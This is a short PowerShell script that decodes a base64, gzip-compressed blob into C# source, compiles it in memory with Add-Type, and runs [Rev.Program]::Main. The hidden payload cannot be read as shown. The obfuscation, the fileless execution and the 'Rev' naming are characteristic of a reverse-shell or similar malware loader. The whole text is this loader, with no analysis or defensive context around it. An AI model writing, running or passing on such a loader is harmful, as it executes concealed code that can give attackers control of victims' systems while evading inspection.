$compressed = "H4sIAAAAAAAEAKWVUWvbMBDH3wv5DoefHDa0ZWxlW+mgbM4IrMlIMvow9qDKF0fUtox0bhJCvvsky2mN18QJuxeRO+l3f53/IqWReQKzjSHMrnoXZeMnGyOxmRIPSKZdmuOa2rnRpJ35JnmSK0NSOEDvIucZmoILhCk+whZ6F2CjKO9TKUCk3Bj4qVWiefZUbGwwxC0JHpWM4ZbLPDSkbbPff4DrxPRh+3zCBelNO+XCCwznoviaSszJ9q2Wa8hxBU/pMBh8escGlx/Zh0s2eDsIXsN7G/1/2rS4M9Jo5Ru/XNd09h3JV8LDBBd+0xR5jBq0X7yyZiX0+P5VF+hOS7KElV+aIF/Zg+y4b0pSw7Q0S7uNdImwO0JfLWWKodt29DbV1qoRq/qFwRcIjql24b8qiCy2SvwImLv2D5lj2HVYLqC2BRuZcZmmEx1lBW1Ci7OTv7e8hw7EAd+0wxpVoDVsUY+1/t2p0EXBZsQ1jfKFYkM7ybF9FxYTWJEM1xicibjRSZlZlxnHeCMggFdufGdSfhmcLTFNozWKkpyeBU8NnkmZYiw1Cut2nsdcx5OSipJqT/0nK9Ya6bNRJ32R2nRqr7Y627hA5cC5ivI47NvpPpcrTc3qScLuuKSh0tFaniav+Yiqd+CFdh3dgeAklhBGa4EFSZVD94N9sV9Q3fNzZS1kt9boPMHO9ofLB0ovpFup/ZW2zcKu/rNw6+4vF350rNIGAAA="
$data = [Convert]::FromBase64String($compressed)
$ms = New-Object System.IO.MemoryStream($data, $false)
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Decompress)
$sr = New-Object System.IO.StreamReader($cs)
$code = $sr.ReadToEnd()
Add-Type -TypeDefinition $code -Language CSharp
[Rev.Program]::Main($null)